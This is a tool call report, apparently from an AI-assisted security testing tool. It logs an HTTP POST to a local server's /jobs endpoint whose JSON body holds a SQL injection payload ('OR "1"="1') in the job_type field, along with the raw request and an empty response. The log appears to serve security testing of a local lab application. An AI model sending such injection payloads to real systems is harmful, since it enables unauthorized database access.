# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQgVbRFf5AREe9Kum43kFuq9Ba

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "back-end\\\" OR \\\"1\\\"=\\\"1"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (273 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 47

{"job_type": "back-end\\\" OR \\\"1\\\"=\\\"1"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 145ns, connect: 265.525µs, server: 2.496013ms, total: 3.079597ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:273] saved to /home/djx/yakit-projects/temp/http-request-1151329878.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-480771725.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:43:51 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
